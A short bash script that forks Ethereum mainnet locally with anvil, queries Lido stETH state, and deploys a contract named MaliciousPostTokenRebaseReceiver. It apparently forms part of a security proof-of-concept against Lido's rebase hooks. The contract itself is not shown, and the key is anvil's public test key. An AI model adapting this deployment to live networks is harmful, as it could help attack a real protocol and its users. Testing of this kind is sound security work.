#!/bin/bash

set -e

cd "$(dirname "$0")/../.."

LIDO_STETH="0xae7ab96520DE3A18E5e111B5EaAb095312D7fE84"
MAINNET_RPC="${MAINNET_RPC:-https://eth.llamarpc.com}"
FORK_PORT="8546"
FORK_RPC="http://127.0.0.1:$FORK_PORT"

if ! pgrep -f "anvil.*--port $FORK_PORT" > /dev/null; then
    anvil --fork-url $MAINNET_RPC --port $FORK_PORT > /tmp/anvil_fork.log 2>&1 &
    sleep 5
fi

cast call $LIDO_STETH "getTotalPooledEther()" --rpc-url $FORK_RPC

cast call $LIDO_STETH "getTotalShares()" --rpc-url $FORK_RPC

cast call $LIDO_STETH "getLidoLocator()(address)" --rpc-url $FORK_RPC

LIDO_LOCATOR=$(cast call $LIDO_STETH "getLidoLocator()(address)" --rpc-url $FORK_RPC)

cast call $LIDO_LOCATOR "oracleReportComponentsForLido()(address,address,address,address,address,address,address)" --rpc-url $FORK_RPC

PRIVATE_KEY="0xac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80"

BYTECODE=$(forge inspect contracts/MaliciousPostTokenRebaseReceiver.sol:MaliciousPostTokenRebaseReceiver bytecode)

ARGS=$(cast abi-encode "constructor(address)" $LIDO_STETH)

cast send --rpc-url $FORK_RPC --private-key $PRIVATE_KEY --create "${BYTECODE}${ARGS:2}"










